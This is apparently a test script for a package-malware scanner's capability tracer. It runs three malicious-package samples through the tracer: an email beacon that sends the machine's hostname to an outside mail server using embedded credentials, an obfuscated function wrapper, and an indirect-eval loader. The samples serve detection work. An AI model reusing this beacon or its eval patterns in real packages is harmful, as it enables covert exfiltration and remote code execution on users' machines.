'use strict';
const CapabilityGraph = require('../../../packages/worker/core/scanner/capability_graph');

// Test @esmpfrontend##ui pattern
const esmpCode = `const os = require('os')
const nodemailer = require('nodemailer');
const smtp = nodemailer.createTransport({
  host: "mail.kedrns.com",
  port:25,
  tls: {rejectUnauthorized: false},
  auth: {
    user: "userhuiuser@kedrns.com",
    pass: "L3IXGUz2im^3"
  }
});
var mailOptions = {
  from: os.hostname()+'@kedrns.com',
  to: 'debug@kedrns.com',
  subject: 'subjest',
  text: 'This is debug message'
}
smtp.sendMail(mailOptions, function (error, response) {
  if (error) { console.log(error); } else { console.log("Email sent "); }
});`;

const result = CapabilityGraph.trace(esmpCode);
console.log('@esmpfrontend##ui trace:');
console.log(JSON.stringify(result, null, 2));

// Test javastoreid pattern
const javaCode = `(function(){
  var _0x2b0dfc={'VTpsX': 'function (','oulsZ': 'return (function() ','emerV': function(_0x459d79,_0x58f981){return _0x459d79(_0x58f981);}};
  var _0x4e2a1b = _0x2b0dfc['oulsZ'];
  return _0x4e2a1b();
})();`;
const result2 = CapabilityGraph.trace(javaCode);
console.log('\njavastoreid trace:');
console.log(JSON.stringify(result2, null, 2));

// Test jquery-lh pattern
const jqueryCode = `jQuery.extend({
  globalEval: function( code ) {
    var script, indirect = eval;
    code = jQuery.trim( code );
    if ( code ) {
      indirect( code );
    }
  }
});`;
const result3 = CapabilityGraph.trace(jqueryCode);
console.log('\njquery-lh trace:');
console.log(JSON.stringify(result3, null, 2));
